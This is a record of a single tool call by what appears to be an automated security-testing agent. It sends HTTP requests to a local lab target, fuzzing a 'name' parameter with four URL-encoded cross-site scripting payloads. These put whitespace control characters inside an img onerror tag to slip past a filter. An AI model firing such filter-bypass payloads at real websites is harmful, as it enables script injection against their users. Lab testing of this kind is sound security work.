# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"Failed","max-requests":4,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","variables":{"payload":["%3C%09img%20src%3Dx%20onerror%3Dalert('XSS')%3E","%3C%0Aimg%20src%3Dx%20onerror%3Dalert('XSS')%3E","%3C%0Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E","%3C%0Dimg%20src%3Dx%20onerror%3Dalert('XSS')%3E"]}},"identifier":"xss_tab_img_bypass"}
```

